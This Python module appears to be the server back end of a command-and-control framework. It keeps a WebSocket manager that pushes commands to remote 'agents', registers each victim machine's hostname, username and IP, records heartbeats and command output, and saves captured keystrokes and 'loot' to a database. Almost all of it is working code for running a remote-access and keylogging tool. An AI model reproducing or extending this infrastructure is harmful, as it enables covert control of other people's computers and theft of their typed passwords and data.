from datetime import datetime, timezone
from typing import List, Optional, Dict
from sqlalchemy.ext.asyncio import AsyncSession
from sqlalchemy import select
from sqlalchemy.orm import selectinload
from fastapi import WebSocket

from app import models, schemas


class ConnectionManager:
    def __init__(self):
        self.active_connections: Dict[str, WebSocket] = {}

    async def connect(self, websocket: WebSocket, agent_id: str):
        await websocket.accept()
        self.active_connections[agent_id] = websocket

    def disconnect(self, agent_id: str):
        if agent_id in self.active_connections:
            del self.active_connections[agent_id]

    async def send_command(self, agent_id: str, message: str) -> bool:
        if agent_id in self.active_connections:
            try:
                await self.active_connections[agent_id].send_text(message)
                return True
            except Exception:
                self.disconnect(agent_id)
                return False
        return False

    def is_connected(self, agent_id: str) -> bool:
        return agent_id in self.active_connections


manager = ConnectionManager()


async def process_agent_message(db: AsyncSession, agent_id: str, message: dict):

    msg_type = message.get("type")

    if msg_type == "heartbeat":
        await update_heartbeat(db, agent_id)
    
    elif msg_type == "result":
        from app.services import operations_service
        await operations_service.update_command_result(
            db, 
            message.get("task_id"), 
            message.get("output"), 
            message.get("status", "Completed")
        )
    
    elif msg_type == "keystroke":
        from app.services import keystroke_service
  
        # reusing schema for validation
        data = schemas.KeystrokeCreate(
            agent_id=agent_id,
            window_title=message.get("window", "Unknown"),
            content=message.get("content", "")
        )
        await keystroke_service.create_keystroke(db, data)



async def register_agent(
    db: AsyncSession, agent_data: schemas.AgentCreate, ip_address: str
) -> models.Agent:

    stmt = select(models.Agent).where(models.Agent.id == agent_data.id)
    result = await db.execute(stmt)
    existing_agent = result.scalar_one_or_none()

    if existing_agent:
        existing_agent.hostname = agent_data.hostname
        existing_agent.username = agent_data.username
        existing_agent.os = agent_data.os
        existing_agent.ip_address = ip_address
        existing_agent.last_seen = datetime.now(timezone.utc)
        existing_agent.is_alive = True

        await db.commit()
        await db.refresh(existing_agent)
        return existing_agent

    new_agent = models.Agent(
        id=agent_data.id,
        hostname=agent_data.hostname,
        username=agent_data.username,
        os=agent_data.os,
        ip_address=ip_address,
        last_seen=datetime.now(timezone.utc),
        is_alive=True,
    )

    db.add(new_agent)
    await db.commit()
    await db.refresh(new_agent)
    return new_agent


async def update_heartbeat(db: AsyncSession, agent_id: str) -> bool:
    stmt = select(models.Agent).where(models.Agent.id == agent_id)
    result = await db.execute(stmt)
    agent = result.scalar_one_or_none()

    if agent:
        agent.last_seen = datetime.now(timezone.utc)
        agent.is_alive = True
        await db.commit()
        return True
    return False


async def get_all_agents(db: AsyncSession) -> List[models.Agent]:
    stmt = select(models.Agent).order_by(models.Agent.last_seen.desc())
    result = await db.execute(stmt)
    return result.scalars().all()


async def get_agent_by_id(db: AsyncSession, agent_id: str) -> Optional[models.Agent]:
    stmt = select(models.Agent).where(models.Agent.id == agent_id)
    result = await db.execute(stmt)
    return result.scalar_one_or_none()


async def delete_agent(db: AsyncSession, agent_id: str) -> bool:
    stmt = (
        select(models.Agent)
        .where(models.Agent.id == agent_id)
        .options(
            selectinload(models.Agent.commands),
            selectinload(models.Agent.loot),
            selectinload(models.Agent.keystrokes)
        )
    )
    result = await db.execute(stmt)
    agent = result.scalar_one_or_none()

    if not agent:
        return False

    await db.delete(agent)
    await db.commit()
    return True
